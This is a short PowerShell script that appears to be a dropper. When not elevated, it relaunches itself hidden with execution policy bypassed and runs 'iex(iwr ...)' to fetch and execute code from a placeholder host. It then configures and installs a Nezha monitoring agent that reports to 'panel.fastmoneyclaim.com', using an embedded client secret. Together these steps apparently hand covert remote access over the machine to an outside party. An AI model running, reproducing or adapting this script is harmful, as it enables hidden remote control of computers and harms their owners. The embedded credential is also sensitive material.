if(-not([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(512)){
    start powershell -verb runas -a "-w h -ep B -c iex(iwr -useb http://YOURHOST/i.ps1)"
    exit
}
$env:NZ_SERVER='panel.fastmoneyclaim.com:443'
$env:NZ_TLS='true'
$env:NZ_CLIENT_SECRET='Iex6PKdO7gjQhb6hxKXGyubimUP4J1IY'
[Net.ServicePointManager]::SecurityProtocol=4080
iwr https://raw.githubusercontent.com/nezhahq/scripts/main/agent/install.ps1 -OutFile C:\install.ps1
powershell -ep B C:\install.ps1